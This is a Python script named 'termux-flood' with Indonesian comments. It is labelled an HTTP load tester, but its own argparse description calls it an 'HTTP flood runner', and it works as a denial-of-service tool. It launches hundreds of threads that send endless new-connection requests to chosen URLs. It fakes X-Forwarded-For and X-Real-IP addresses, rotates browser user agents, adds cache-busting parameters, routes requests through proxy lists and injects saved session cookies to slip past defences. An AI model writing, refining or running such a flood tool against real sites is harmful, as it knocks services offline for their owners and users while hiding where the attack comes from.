#!/usr/bin/env python3
"""
termux-flood — HTTP load tester untuk Termux.

Stdlib only. Multi-threaded HTTP/1.1 dengan connection: close per request,
sehingga setiap hit = TCP handshake baru. Tiga metode (GET/POST/HEAD)
dipilih per request saat MIX. Proxy opsional (HTTP atau SOCKS5 lewat PySocks
kalau terpasang). Cookie session opsional — kalau ada cookies.json di
direktori kerja, header Cookie otomatis diinjeksi.

Safety:
  - Dry-run mode: 1 request, cek reachability, print status.
  - Ctrl-C: drain workers, print final stats, exit 0.
  - Target tidak valid / connection refused: warning, tetap coba lagi.
"""

import argparse
import json
import random
import socket
import ssl
import string
import sys
import threading
import time
import urllib.parse
from pathlib import Path

UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
]

_stats_lock = threading.Lock()
_stats = {
    "req": 0,
    "ok": 0,
    "err": 0,
    "bytes": 0,
    "start": time.time(),
}
_stop = threading.Event()
_proxy_list = []
_cookie_hdr = ""


def rand_str(n: int) -> str:
    alphabet = string.ascii_letters + string.digits
    return "".join(random.choices(alphabet, k=n))


def load_proxies(path: str) -> list[dict]:
    """Parse proxy list into urllib-style dicts. Supports http:// and socks5h://."""
    out = []
    for line in Path(path).read_text().splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        if line.startswith(("http://", "https://")):
            out.append({"type": "http", "url": line})
        elif line.startswith(("socks5://", "socks5h://")):
            out.append({"type": "socks5", "url": line})
        elif ":" in line:
            out.append({"type": "http", "url": "http://" + line})
    return out


def load_cookies() -> str:
    """If cookies.json exists next to script, build a Cookie header from it."""
    p = Path(__file__).parent / "cookies.json"
    if not p.exists():
        return ""
    try:
        arr = json.loads(p.read_text())
        return "; ".join(f"{c['name']}={c['value']}" for c in arr)
    except Exception:
        return ""


def load_targets(args) -> list[str]:
    if args.target:
        return [args.target]
    if args.targets:
        out = []
        for line in Path(args.targets).read_text().splitlines():
            line = line.strip()
            if line and not line.startswith("#"):
                out.append(line)
        return out
    print("[-] no target — pass --target or --targets", file=sys.stderr)
    sys.exit(2)


def parse_target(url: str):
    """Split URL into (scheme, host, port, path). Handles http/https default ports."""
    p = urllib.parse.urlparse(url)
    if p.scheme not in ("http", "https"):
        raise ValueError(f"unsupported scheme: {p.scheme}")
    host = p.hostname
    if not host:
        raise ValueError(f"no host in {url}")
    port = p.port or (443 if p.scheme == "https" else 80)
    path = p.path or "/"
    if p.query:
        path += "?" + p.query
    return p.scheme, host, port, path


def build_request(args, url_info, method: str | None = None) -> bytes:
    scheme, host, port, path = url_info
    if method is None:
        method = "GET" if args.method == "MIX" else args.method
        if args.method == "MIX":
            method = random.choices(["GET", "POST", "HEAD"], weights=[6, 3, 1])[0]

    ua = random.choice(UA_POOL)
    xff = ".".join(str(random.randint(1, 254)) for _ in range(4))
    host_hdr = host if port in (80, 443) else f"{host}:{port}"

    cache_buster = f"?_={int(time.time()*1000)}&r={rand_str(6)}" if "?" not in path else f"&_={int(time.time()*1000)}&r={rand_str(6)}"
    path_with_buster = path + cache_buster

    lines = [
        f"{method} {path_with_buster} HTTP/1.1",
        f"Host: {host_hdr}",
        f"User-Agent: {ua}",
        "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language: en-US,en;q=0.9",
        "Accept-Encoding: identity",
        "Connection: close",
        f"X-Forwarded-For: {xff}",
        f"X-Real-IP: {xff}",
        "Cache-Control: no-cache",
        "Pragma: no-cache",
    ]
    if _cookie_hdr:
        lines.append(f"Cookie: {_cookie_hdr}")

    if method == "POST":
        body = rand_str(args.body_size).encode()
        lines.append(f"Content-Type: application/octet-stream")
        lines.append(f"Content-Length: {len(body)}")
        return ("\r\n".join(lines) + "\r\n\r\n").encode() + body
    return ("\r\n".join(lines) + "\r\n\r\n").encode()


def one_request(url_info, args) -> tuple[bool, int]:
    scheme, host, port, _ = url_info
    payload = build_request(args, url_info)

    proxy = None
    if _proxy_list:
        proxy = random.choice(_proxy_list)

    sock = None
    try:
        if proxy and proxy["type"] == "socks5":
            try:
                import socks  # PySocks
                pu = urllib.parse.urlparse(proxy["url"])
                sock = socks.socksocket()
                sock.set_proxy(socks.SOCKS5, pu.hostname, pu.port or 1080)
                sock.settimeout(args.timeout)
                sock.connect((host, port))
            except ImportError:
                # no PySocks, fall back to direct
                sock = socket.create_connection((host, port), timeout=args.timeout)
        elif proxy and proxy["type"] == "http":
            pu = urllib.parse.urlparse(proxy["url"])
            sock = socket.create_connection((pu.hostname, pu.port or 8080), timeout=args.timeout)
            # CONNECT tunnel
            connect_req = f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n"
            sock.sendall(connect_req.encode())
            resp = sock.recv(4096)
            if b" 200 " not in resp.split(b"\r\n", 1)[0]:
                raise OSError("proxy CONNECT failed")
        else:
            sock = socket.create_connection((host, port), timeout=args.timeout)

        if scheme == "https":
            ctx = ssl._create_unverified_context()
            sock = ctx.wrap_socket(sock, server_hostname=host)

        sock.sendall(payload)
        received = 0
        while True:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            received += len(chunk)
            if received > 131072:
                break
        return True, received
    except Exception:
        return False, 0
    finally:
        if sock is not None:
            try:
                sock.close()
            except Exception:
                pass


def worker(url_list, args):
    while not _stop.is_set():
        url = random.choice(url_list)
        try:
            info = parse_target(url)
        except Exception:
            continue
        ok, nbytes = one_request(info, args)
        with _stats_lock:
            _stats["req"] += 1
            _stats["bytes"] += nbytes
            if ok:
                _stats["ok"] += 1
            else:
                _stats["err"] += 1
        if args.delay > 0:
            time.sleep(args.delay + random.uniform(0, args.delay * 0.2))


def stats_loop(interval: float = 5.0, as_json: bool = False):
    prev = {"req": 0, "ok": 0, "err": 0, "bytes": 0}
    prev_t = time.time()
    while not _stop.is_set():
        time.sleep(interval)
        with _stats_lock:
            snap = dict(_stats)
        dt = time.time() - prev_t
        dr = (snap["req"] - prev["req"]) / dt
        de = (snap["err"] - prev["err"]) / dt
        db = (snap["bytes"] - prev["bytes"]) / dt
        if as_json:
            print(json.dumps({
                "t": time.strftime("%H:%M:%S"),
                "total": snap["req"],
                "ok": snap["ok"],
                "err": snap["err"],
                "req_s": round(dr, 1),
                "err_s": round(de, 1),
                "kb_s": round(db / 1024, 1),
            }), flush=True)
        else:
            print(
                f"[{time.strftime('%H:%M:%S')}] "
                f"tot={snap['req']:>9}  ok={snap['ok']:>9}  err={snap['err']:>9}  "
                f"req/s={dr:>7.1f}  err/s={de:>7.1f}  bw={db/1024:>8.1f} KB/s",
                flush=True,
            )
        prev, prev_t = snap, time.time()


def dry_run(url: str, args):
    try:
        info = parse_target(url)
    except Exception as e:
        print(f"[-] target invalid: {e}", file=sys.stderr)
        sys.exit(2)
    t0 = time.time()
    ok, nbytes = one_request(info, args)
    dt = time.time() - t0
    print(f"[dry] target={url}")
    print(f"[dry] scheme={info[0]} host={info[1]} port={info[2]} path={info[3]}")
    print(f"[dry] ok={ok} bytes={nbytes} elapsed={dt:.3f}s")
    if not ok:
        sys.exit(3)


def main():
    global _proxy_list, _cookie_hdr

    ap = argparse.ArgumentParser(description="Termux HTTP flood runner")
    g = ap.add_mutually_exclusive_group(required=True)
    g.add_argument("--target", help="single target URL")
    g.add_argument("--targets", help="file with one URL per line")
    ap.add_argument("--threads", type=int, default=200)
    ap.add_argument("--seconds", type=int, default=0, help="0 = forever")
    ap.add_argument("--delay", type=float, default=0.0)
    ap.add_argument("--timeout", type=float, default=5.0)
    ap.add_argument("--method", choices=["GET", "POST", "HEAD", "MIX"], default="MIX")
    ap.add_argument("--body-size", type=int, default=4096)
    ap.add_argument("--proxy", help="single proxy URL")
    ap.add_argument("--proxy-file", help="file with proxies, one per line")
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    if args.proxy:
        _proxy_list = load_proxies_from_arg(args.proxy)
    if args.proxy_file:
        _proxy_list = load_proxies(args.proxy_file)
    _cookie_hdr = load_cookies()

    targets = load_targets(args)

    if args.dry_run:
        dry_run(targets[0], args)
        return

    print(f"[*] targets: {len(targets)}")
    for t in targets[:5]:
        print(f"    {t}")
    if len(targets) > 5:
        print(f"    ... and {len(targets) - 5} more")
    print(f"[*] threads={args.threads} method={args.method} "
          f"delay={args.delay}s timeout={args.timeout}s "
          f"stop={args.seconds or 'never'} cookies={'yes' if _cookie_hdr else 'no'} "
          f"proxies={len(_proxy_list)}")

    threading.Thread(target=stats_loop, args=(5.0, args.json), daemon=True).start()

    threads = []
    for _ in range(args.threads):
        t = threading.Thread(target=worker, args=(targets, args), daemon=True)
        t.start()
        threads.append(t)

    try:
        if args.seconds > 0:
            time.sleep(args.seconds)
            _stop.set()
        else:
            while not _stop.is_set():
                time.sleep(1)
    except KeyboardInterrupt:
        print("\n[*] stopping…", flush=True)
        _stop.set()

    for t in threads:
        t.join(timeout=3.0)

    with _stats_lock:
        s = dict(_stats)
    elapsed = time.time() - s["start"]
    print(
        f"\n[+] done: total={s['req']} ok={s['ok']} err={s['err']} "
        f"bytes={s['bytes']} elapsed={elapsed:.1f}s "
        f"rate={s['req']/elapsed:.1f} req/s",
        flush=True,
    )


def load_proxies_from_arg(s: str) -> list[dict]:
    if s.startswith(("http://", "https://")):
        return [{"type": "http", "url": s}]
    if s.startswith(("socks5://", "socks5h://")):
        return [{"type": "socks5", "url": s}]
    return [{"type": "http", "url": "http://" + s}]


if __name__ == "__main__":
    main()
